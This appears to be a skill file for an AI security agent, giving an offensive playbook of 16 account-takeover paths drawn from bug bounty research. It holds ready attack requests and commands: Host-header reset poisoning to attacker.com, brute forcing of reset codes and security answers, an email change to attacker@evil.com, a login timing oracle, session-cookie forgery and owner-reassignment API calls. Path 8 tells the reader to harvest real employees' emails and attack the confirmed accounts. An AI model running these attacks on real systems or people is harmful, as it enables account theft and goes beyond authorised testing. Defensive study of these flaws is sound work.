---
name: hunt-ato
description: "Hunt account takeover taxonomy — 16 distinct paths to ATO, plus chains. Each path is Critical only when you demonstrate takeover of a SECOND test account B from attacker A's session. Password-reset family: (1) host-header reset poisoning, (2) Referer/open-redirect token leak, (3) predictable or tokenless reset, (4) token no-expiry/reuse/cross-account. Then: (5) email change without re-auth, (6) JWT forgery to another identity (crypto mechanics → hunt-jwt-crypto), (7) password change without step-up + login oracle, (8) social-recovery / security-question brute, (9) SSO subdomain takeover at OAuth redirect_uri, (10) pre-account / unverified-account claim, (11) passwordless / magic-link abuse by identifier. Researcher-blog paths: (12) enumerable-identifier lookup → owner reassignment, (13) employee/admin sibling-app pivot, (14) staging→prod cred reuse + 2FA-rebind, (15) forge session via weak signing secret, (16) API-gateway auth-context confusion. Chains: cookie theft + password oracle + no step-up = persistent ATO; lax redirect_uri = auth-code theft. Validate: real takeover of B from A; OOB/Collaborator confirm blind token-leak steps. Isolated password-reset primitives → hunt-forgot-password. Use when hunting ATO or chaining primitives toward Critical."
sources: hackerone_public, public_research, sam_curry, portswigger_research
report_count: 16
---

## ATO — ACCOUNT TAKEOVER TAXONOMY
> 16 distinct paths. ATO is a destination class, not a single bug — each path below is a primitive that becomes Critical only when you demonstrate takeover of a SECOND account (test account B) you do not control, from attacker A's session/IP/device. A path that only locks you out of your own account, or only works when you already hold the victim's password AND session, is not a standalone ATO.

### Path 1: Password Reset Poisoning (Host-Header)
```bash
POST /forgot-password HTTP/1.1
Host: attacker.com                 # primary Host swap
# OR keep real Host and add one of:
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Forwarded-Server: attacker.com
# OR dual-Host smuggling:  Host: target.com\r\nHost: attacker.com

email=victimB@company.com
```
The reset mailer builds the link from the request Host header → link points to `attacker.com/reset?token=XXXX`. **Confirmation = OOB, not response-based:** point the header at a Burp Collaborator / unique DNS name and read the actual email (use a controlled victim B inbox you own for the test). If the token only appears in the email body that lands at your Collaborator host, you have proof.
**False-positive killer:** many apps put `attacker.com` in the email but the actual link domain is server-pinned — read the email, do not infer from the reflected header.

### Path 2: Reset Token in Referer / Open-Redirect Leak
```
GET /reset-password?token=ABC123
→ page loads third-party resource: <script src="https://analytics.com/t.js">
→ browser sends  Referer: https://target.com/reset-password?token=ABC123
→ token exfiltrated to every off-origin host the page calls
```
Also test reset pages that 302 to an open redirect carrying the token in the URL. **Proof:** capture the outbound request in the Network tab (or Collaborator if you control the off-origin host) showing the full token in the Referer. Mitigated by `Referrer-Policy: no-referrer` + tokens in POST body — note their absence.

### Path 3: Predictable / Weak Reset Tokens
```bash
# 6-digit numeric OTP-style reset code, no rate limit:
ffuf -u "https://target.com/api/reset/verify" -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"victimB@company.com","code":"FUZZ"}' \
  -w <(seq -w 000000 999999) -mc 200 -fr "invalid" -t 5
# time-based tokens: capture 5 tokens, diff — md5(timestamp)/sequential int = predictable
```
**Discipline:** request the victim-B token yourself (you own B), confirm entropy by sampling, THEN show a fresh brute lands. A rate-limit-only finding on `/forgot-password` is routinely rejected — the impact is token guessing, not request flooding.

**Strongest variant — NO token at all.** Read the client-side JS for the reset flow before assuming a token exists: some reset endpoints accept `{email, password, passwordConfirmation}` and set the new password with no confirmation token whatsoever. (Subaru STARLINK admin `POST /forgotPassword/resetPassword.json` — https://samcurry.net/hacking-subaru)
```bash
POST /forgotPassword/resetPassword.json
{"email":"victimB@corp.com","password":"Example123!","passwordConfirmation":"Example123!"}
# 200 "success" = account reset, no email/token round-trip = instant ATO of any enumerable email
```
**OTP/TOTP-leak oracle variant.** An API endpoint returns the account's current 2FA/TOTP code — enter it in the reset-confirm step. (BMW `GET /rest/api/chains/accounts/{uid}/totp` → 7-digit code → completes the "forgot password" OTP challenge — https://samcurry.net/web-hackers-vs-the-auto-industry). Grep JS/WADL for `totp`, `otp`, `code`, `generateCode` reachable unauthenticated.

### Path 4: Token No-Expiry / Reuse / Cross-Account
```
Expiry:  request token → wait 2h → still valid? = bug
Reuse:   use token once → use again → still valid? = bug
Multi:   request token#1, then token#2 → is token#1 still valid? (should be invalidated)
Cross:   does B's token reset A's password if you swap the userid/email param? = IDOR-in-reset
```

### Path 5: Email Change Without Re-Auth
```bash
PUT /api/user/email HTTP/1.1
Cookie: session=ATTACKER_A_SESSION
{"new_email":"attacker@evil.com"}     # no current_password, no OTP, no email-confirm
```
If the change takes effect with no current-password challenge and no confirm-link to the OLD address, trigger password reset → reset lands at attacker mailbox → ATO. The strongest variant skips even the new-address confirmation. Branded pattern: account-link / email-change → ATO via missing re-auth.

### Path 6: JWT Manipulation (forge a token to another identity)
The ATO-relevant point: if session identity rides in a JWT whose signature the server mis-validates, forge the token to assert victim B (`sub`/`email`/`role`) and you own B. **The crypto forgery mechanics — alg:none, RS256→HS256 key confusion, weak-HMAC cracking (`hashcat -m 16500`), `kid`/`jku` injection, JWK→PEM conversion — are owned by `hunt-jwt-crypto`. Do not reproduce them here; load that skill to actually mint the token.**
**Validate (the ATO gate):** the forged token must perform an authorized action AS victim B at a privileged endpoint (`GET /api/users/B`, `/api/admin`). Decoding or forging a token is not impact. If the server ignores the forged `sub` and keys the session off a server-side cookie/store, the JWT is not the trust boundary → no finding.

### Path 7: Password Change Without Step-Up + Login Oracle
```bash
# (a) password-change endpoint accepts a new password with no current-password / no MFA challenge:
POST /api/account/password
Cookie: session=STOLEN_B_COOKIE        # from XSS, session-fixation, or token leak
{"new_password":"Pwned#2026"}          # no "current_password" field
#
# (b) login oracle to find a valid password without an existing cookie — measure response delta:
for p in $(cat candidates.txt); do
  t=$(curl -s -o /dev/null -w '%{time_total}' -d "user=victimB&pass=$p" https://target.com/login)
  printf '%s\t%s\n' "$t" "$p"
done | sort -n     # bcrypt-vs-fast-reject timing gap, or response-length diff, leaks valid pass
```
A no-step-up password-change endpoint is the **persistence multiplier**: cookie theft (transient) + this = attacker sets a new password from the stolen cookie → owns B from any device/IP, victim locked out. **False-positive check:** confirm there is genuinely no current-password / MFA gate — many APIs accept the field as optional but still 403 server-side; replay without the field and read the actual state change (try logging in with the new password from a clean browser).

### Path 8: Social-Recovery / Security-Question Abuse
```bash
# Security answers are low-entropy and often unthrottled. Brute the recovery-answer endpoint:
ffuf -u "https://target.com/account/recover/answer" -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"victimB@company.com","question":"pet","answer":"FUZZ"}' \
  -w common-answers.txt -mc 200 -fr "incorrect" -t 5
# also test: answers returned/echoed in /api/me or recovery page source (client-side check)
# and: question itself reveals PII the answer to which is OSINT-able (mother maiden, first school)
```
**The security-question endpoint doubles as an email-validity oracle** (returns the question only for valid accounts → enumerate principals before brute). (Subaru `GET /adminProfile/getSecurityQuestion.json?email=` — https://samcurry.net/hacking-subaru). Harvest candidate emails from LinkedIn + corp convention (`[first_initial][last]@corp.com`), filter through the oracle, then attack the confirmed ones.
Pair with `offensive-osint`: many "secret" answers (birth city, pet, school) are public on social profiles → no brute needed. **Validate** by completing the recovery flow end-to-end into a session on account B.

### Path 9: SSO Subdomain Takeover at OAuth redirect_uri
```bash
# (a) enumerate accepted redirect_uri patterns — does the provider accept *.target.com subdomains?
GET /oauth/authorize?client_id=...&redirect_uri=https://anything.target.com/cb&response_type=code
# (b) find a dangling subdomain (CNAME -> deprovisioned Heroku/S3/Azure/GH-Pages) via hunt-subdomain:
dig +short staging.target.com    # CNAME -> nonexistent-app.herokuapp.com  (NXDOMAIN on the target)
# (c) claim that host on the cloud provider, serve a callback that logs the ?code=
# (d) send victim B the crafted authorize URL -> their code/token lands on your claimed subdomain
```
**Confirmation = OOB:** the auth `code` (or implicit `access_token`) must actually arrive at the host you claimed — log it server-side and exchange it for B's token. A redirect_uri that merely *reflects* an off-origin value but bounces the code through a server-pinned exchange is not exploitable. Decode any error body as JSON, not substring — `AADSTS50076` / claims-challenge responses contain a literal `access_token` substring inside the claims field that is NOT a usable token.

### Path 10: Pre-Account / Unverified-Account Takeover
The victim's account exists in a pending/unverified state (invite not accepted, signup email never confirmed, or no email on file). Claim it first: register or attach your controlled email to that identity, then let the victim complete SSO/OTP login and inherit the attacker-seeded state — or trigger a reset once your email is attached. Test invite/pending flows and any endpoint that writes an email to an account lacking a confirmed one; confirm the victim, after signing in, lands in the account you seeded. High impact, no token interaction. Disclosed: reports/1679734, reports/394329.

### Path 11: Passwordless / Magic-Link Abuse by Identifier
A passwordless-signup / magic-login / OTP-login endpoint that sets or resets a password (or issues a session) given only an enumerable identifier (phone/email), with no token step. Probe `*passwordless*`, `*magic*`, `*/otp-login`, `*/signup`: does supplying only a phone/email set the password or return a session for that identity? Enumerate identifiers to prove arbitrary-account reach; validate by taking test account B via its number alone. Disclosed: reports/143717.

### ATO Severity Gate
- **Critical** — zero/low victim interaction: Host-header reset poisoning, JWT forgery to victim endpoint, lax-redirect_uri auth-code theft, IDOR-driven email change → reset.
- **High** — one email click OR a pre-existing session/cookie required (Referer leak, no-step-up password change behind cookie theft).
- **Medium** — requires phishing + active user interaction (OAuth-link CSRF needing the victim to click + be logged in).
- **Low** — attacker must be MitM, or only self-account impact.

---

## Techniques From Researcher Blogs

Distilled generalizable ATO primitives from large real-world chains. These extend the 11 Paths above — several are the *recon* half that turns a known Path into Critical at scale.

### Path 12: Enumerable-identifier account lookup → ownership reassignment
The highest-impact pattern in the corpus. An **enumerable identifier** (VIN, license plate→VIN, email, phone, surname+ZIP, member number) resolves to a full account record through an employee/dealer/admin API — and the same API lets you **reassign the primary owner / add an authorized user**. No victim interaction, no notification. (Kia license-plate chain, https://samcurry.net/hacking-kia; Subaru surname+ZIP, https://samcurry.net/hacking-subaru)
```
# Canonical 4-step ownership-takeover shape (Kia dealer APIGW):
1. authenticate (even a self-registered dealer/partner account)         -> session token
2. lookup victim by identifier:    POST /dec/dlr/dvl {"vin":"<VIN>"}     -> leaks name/email/phone
3. demote current owner:           POST /dec/dlr/rvp {"vin","loginId":victim_email,"dealerCode":...}
4. add attacker as primary:        POST /ownr/dicve {"vin","loginId":attacker_email}
```
- **Where:** employee/dealer/fleet/admin APIs, "add recipient / add authorized user / transfer / change owner" endpoints.
- **Probe:** take any object you own (your own car/account), find the call that adds a *second* user or changes owner, then swap in a victim identifier you enumerated in step 2.
- **Signal:** server accepts the reassignment and you receive management/command rights over the victim's object; **victim gets no notification** (confirm this — it's the severity multiplier).
- **ATO = Critical:** full control via identifier alone. The auto-industry lesson generalizes to any platform where support/dealer staff have broad lookup+modify by design (loyalty, telecom, SaaS tenant admin).

### Path 13: Pivot to the employee/admin sibling app (broader perms than the customer app)
When the customer app is well-secured, the *employee-facing* app on a sibling host usually isn't — and it can act on every account. Finding it is the whole game. (Subaru `my.subaru.com` CNAME → `subarucs.com` → `portal.prod.subarucs.com`; Spireon `admin.spireon.com`; Points.com `console.points.com`; ClubWPT `coin-admin.*`)
```bash
nslookup my.target.com            # follow CNAMEs to the real backend domain (vendor/internal)
# then subdomain-sweep that backend domain for: portal. / admin. / console. / coin-admin. / *-dealer.
# Censys/crt.sh cert search finds origins hidden behind Cloudflare Zero Trust
subs targetbackend.com | grep -iE "admin|portal|console|dealer|ops|internal"
```
**Signal:** a login panel on an internal/vendor host whose JS references customer-management routes. Chain with Path 1/12/16. **Escalate** through its own weaknesses: tokenless reset (Path 3 variant), weak staging creds, `.env`/`.git` exposure.

### Path 14: Staging credentials & reused user IDs cross into production
Dev/staging shares an auth store, credential, or numeric `uid` space with production. Creds/secrets found in a staging box or leaked source authenticate to prod; a `uid` seen in staging is the same record in prod. (ClubWPT: `.git`/`.env` leak → hardcoded admin usernames → weak password `123456` on staging → **same creds + same uid on production**, then unauthenticated 2FA-rebind — https://samcurry.net/hacking-clubwpt-gold)
```bash
# recon: dev/outsourced hosts named in JS env vars (VITE_*, API_BASE), then ffuf for exposure
ffuf -u https://staging-host/FUZZ -w list   # look for .env, .git/, swagger
# GitHack the exposed .git -> read source for hardcoded users + 2FA-bind/reset logic
# then replay the SAME username/password/uid against the production origin (Censys for origin IP)
```
**Unauthenticated 2FA-bind:** an `/otp/bind` (or similar) endpoint that sets *anyone's* OTP secret by `uid` with no auth → you set the secret, then satisfy 2FA yourself. Grep leaked source for OTP-bind/update functions that take `uid` + `secret` from input. **ATO:** staging→prod cred reuse + 2FA-rebind = full admin of production back office. Cross-ref `hunt-mfa-bypass`, `hunt-source-leak`.

### Path 15: Forge the session by cracking a weak signing secret
A signed-but-not-encrypted session (Flask cookie, signed JWT, any HMAC blob carrying `roles`/`groups`/`user_id`) signed with a guessable secret → re-sign with elevated claims. (Points.com Flask secret = `"secret"`, re-signed with `groups:['admin']` + `configeditor` role → global admin console — https://samcurry.net/points-com)
```bash
# identify a Flask-style cookie (base64 . timestamp . sig), then crack the secret:
cookiemonster -cookie ".eJw...."              # or flask-unsign --unsign --wordlist
flask-unsign -s -S "secret" -c "{...'groups':['admin'],'roles':[{'role':'.../configeditor'}]...}"
```
**False-positive check:** confirm the cookie body has no server-unpredictable bound value (server-side session id checked against a store). If editing `roles`/`groups` and re-signing actually unlocks admin UI/endpoints, it's real. **ATO:** arbitrary-identity + arbitrary-role = Critical. Cross-ref `hunt-session`, `hunt-jwt-crypto`.

### Path 16: API-gateway auth-context confusion (header injection / replay / shared key)
Front-ends that proxy to a backend via a header-driven gateway leak the trust boundary. Three recurring shapes:
- **Channel/session header swap:** the proxy forwards `Httpmethod`/`Apiurl`/`Appid`/`Sid` headers you control; register on a low-trust channel, then send its token to high-trust gateway routes. (Kia `apigwServlet.html`, https://samcurry.net/hacking-kia)
- **Replay-to-bypass intermittent authz:** a shared static `Apikey` + `Authorization: Bearer undefined` + `Cb_session: unauthenticateduser`; the backend authorizes *intermittently*, so **replaying the same request 2–3×** returns 200. Never conclude "authorized endpoint" from one 403 — replay. (Cox `api/cbma`, https://samcurry.net/hacking-millions-of-modems)
- **Static-asset routing quirk / path trick** to reach the proxied backend (append `%2f`, `%0d`, `?`, `#` to dodge a frontend route rule) — exposes swagger/API docs enumerating hundreds of backend routes. (Cox `%2f`; Spireon `%0dadmin`)
```bash
# detect the reverse-proxy boundary: a specific base path 500s while siblings 301 -> that path is proxied
GET /api/cbma/example        -> 500 (proxied backend)
GET /api/anything/example    -> 301 (served by frontend)
# recover hidden docs through the proxy:
GET /api/.../swagger-ui/swagger-initializer.js%2f    -> 200, enumerate every backend route
```
**Signal:** auth state is decided by a header/key you can supply or by timing, not by your real identity. **ATO:** customer-search → account PII → device/command routes (telecom), or user-management routes (SaaS). Cross-ref `hunt-shadow-api`, `hunt-api-misconfig`.

---

## Related Skills & Chains

- **`hunt-idor`** — The most reliable ATO primitive that needs no email control and no race. Chain primitive: `PATCH /api/users/{victimB_uid}` with attacker-A session + victim UID + `{"email":"attacker@evil.com"}` → trigger password reset → reset email arrives at attacker → full ATO, zero victim interaction (Path 5 + IDOR = Critical).
- **`hunt-mfa-bypass`** — Path 7 is only Critical if it also bypasses MFA. Chain primitive: password-change endpoint accepts a new password with no current-password challenge AND no MFA step-up → cookie theft (XSS / token leak) + login timing oracle → set new password from the stolen cookie → MFA-less ATO from any IP/device.
- **`hunt-oauth`** — Path 9 lives here. Chain primitive: `redirect_uri` validation accepts subdomain match (`*.target.com`) + `hunt-subdomain` reveals a dangling CNAME on `staging.target.com` → claim it on Heroku/S3 → host an OAuth callback → victim clicks the crafted authorize URL → code lands on the attacker subdomain → exchange for token → ATO. Always JSON-parse OAuth error bodies; never substring-match `access_token`.
- **`hunt-jwt-crypto`** — Path 6's forgery mechanics live here (NOT hunt-api-misconfig, which disclaims JWT crypto). Chain primitive: session identity rides in a JWT → alg:none strip, RS256→HS256 key confusion (sign with the JWKS public key as the HMAC secret), `kid`/`jku` injection, or weak-secret crack (`hashcat -m 16500`) → re-mint the token asserting victim B's `sub`/`role` → authorized action as B. Load it to mint the token; validate per Path 6's ATO gate.
- **`hunt-forgot-password`** — reciprocal boundary with Paths 1-4 (reset poisoning, Referer/open-redirect token leak, predictable/tokenless reset, no-expiry/reuse). An isolated password-reset primitive in its own right → report via `hunt-forgot-password`; the same primitive escalated into a full account-takeover chain (reset → session as B, or reset+IDOR, or reset+no-step-up persistence) → here.
- **`hunt-host-header`** — Path 1 canonical primitive. Chain primitive: `POST /forgot-password` with `Host`/`X-Forwarded-Host: attacker.com` → mailer builds the link from the request Host → link points to `attacker.com/reset?token=XXXX` → victim clicks → token leaked → ATO. Confirm via Collaborator-hosted domain reading the real email, not the reflected header.
- **`offensive-osint`** — Path 8 force-multiplier: most security-question answers (birth city, pet, first school, mother's maiden name) are OSINT-able from social profiles → recover account B with no brute force at all.
- **`security-arsenal`** — Pull the Password-Reset Bypass Tables (`X-Forwarded-Host`, `X-Host`, `X-HTTP-Host-Override`, dual-Host smuggling), token-entropy payloads (sequential numeric, time-based predictable), the JWT attack table, and the always-rejected list for "rate-limit on /forgot-password" reports.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an ATO that needs the victim to click a link AND enter credentials AND pass CAPTCHA. The reproducibility step (10-minute fresh-browser walkthrough taking over test account B from attacker A's session) separates Critical-paid from Self-XSS-tier rejected.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### OAuth Non-Happy Path to ATO (2024, #8)
- **What:** ATO by exploiting error/edge-case OAuth flows that skip validation steps
- **When to use:** any OAuth/OIDC login — test non-happy paths (invalid state, mismatched redirect_uri, expired codes, duplicate authorization)
- **Key insight:** error-handling code paths often skip CSRF/state validation, allowing code injection or session fixation; test every error branch, not just the happy path
- URL: https://blog.voorivex.team/oauth-non-happy-path-to-ato

### ChatGPT ATO via Wildcard Web Cache Deception (2024, #9)
- **What:** Account takeover by tricking CDN into caching authenticated API responses
- **When to use:** targets with CDN/cache layer in front of authenticated API endpoints
- **Key insight:** append `.css` or `.js` extension to authenticated API endpoints (`/api/auth/session/x.css`) — CDN caches as static, attacker fetches cached session token
- URL: https://nokline.github.io/bugbounty/2024/02/04/ChatGPT-ATO.html

### Google Cloud ATO via URL Parsing Confusion (2025)
- **What:** ATO on Google Cloud console via URL parser differential between frontend router and backend
- **When to use:** targets where login/callback URLs pass through multiple parsers
- **Key insight:** parser disagreement on authority component (`user@host` vs `user%40host`) redirects to attacker-controlled host while passing server-side validation
- URL: https://infosecwriteups.com/google-cloud-account-takeover-via-url-parsing-confusion-c5e47389b7c7

### Puny-Code 0-Click Account Takeover (2025)
- **What:** IDN homograph attack on email-based account flows — punycode domain delivers to attacker
- **When to use:** password reset, email verification, or account linking flows that compare email domains
- **Key insight:** register `xn--exmple-cua.com` (looks like `exämple.com`) — app normalizes punycode inconsistently → password reset emails for `user@example.com` redirected
- URL: https://blog.voorivex.team/puny-code-0-click-account-takeover

### Zoom ATO: Cookie Tossing + OAuth Dirty Dancing (2024)
- **What:** Full Zoom ATO chaining cookie tossing, OAuth flow manipulation, and browser permission hijacking
- **When to use:** targets on shared-suffix domains (e.g., `*.target.com`) with OAuth login
- **Key insight:** cookie tossing from subdomain XSS sets malicious OAuth state cookie on parent domain → hijacks OAuth callback; combined with WAF bypass via browser-specific encoding
- URL: https://nokline.github.io/bugbounty/2024/06/07/Zoom-ATO.html

### SSO Gadgets: Escalate (Self-)XSS to ATO (2023)
- **What:** Systematic method to escalate self-XSS into ATO using SSO/OAuth gadgets
- **When to use:** when you have a self-XSS or limited XSS and the target uses SSO/OAuth
- **Key insight:** self-XSS + OAuth `redirect_uri` open redirect + `response_mode=fragment` = steal OAuth token from URL fragment via XSS
- URL: https://security.lauritz-holtmann.de/post/xss-ato-gadgets/

### nOAuth: Microsoft OAuth Misconfiguration → Full ATO (2023)
- **What:** Apps using Microsoft OAuth trust `email` claim without verifying ownership
- **When to use:** any app using Microsoft/Azure AD OAuth for login
- **Key insight:** Azure AD lets users set arbitrary `email` on their profile — apps matching accounts by `email` claim instead of `sub`/`oid` allow ATO by changing your email to victim's
- URL: https://www.descope.com/blog/post/noauth

### CSPT to Account Takeover (2023)
- **What:** Client-side path traversal in API calls chained to ATO via CSRF-like state changes
- **When to use:** SPAs where user input flows into API URL paths (e.g., `/api/users/{input}/settings`)
- **Key insight:** inject `../` into path parameters to pivot API calls — turning a profile fetch into an admin action, all client-side
- URL: https://kapytein.nl/from-an-innocent-client-side-path-traversal-to-account-takeover

### ATO via DNS Rebinding (2024)
- **What:** DNS rebinding attack to bypass same-origin policy and take over accounts
- **When to use:** targets with localhost/internal service APIs accessible from the browser
- **Key insight:** attacker domain resolves to target's internal IP after initial DNS check — JavaScript on the attacker page can now read responses from the internal API as same-origin
- URL: https://blog.voorivex.team/account-takeover-due-to-dns-rebinding
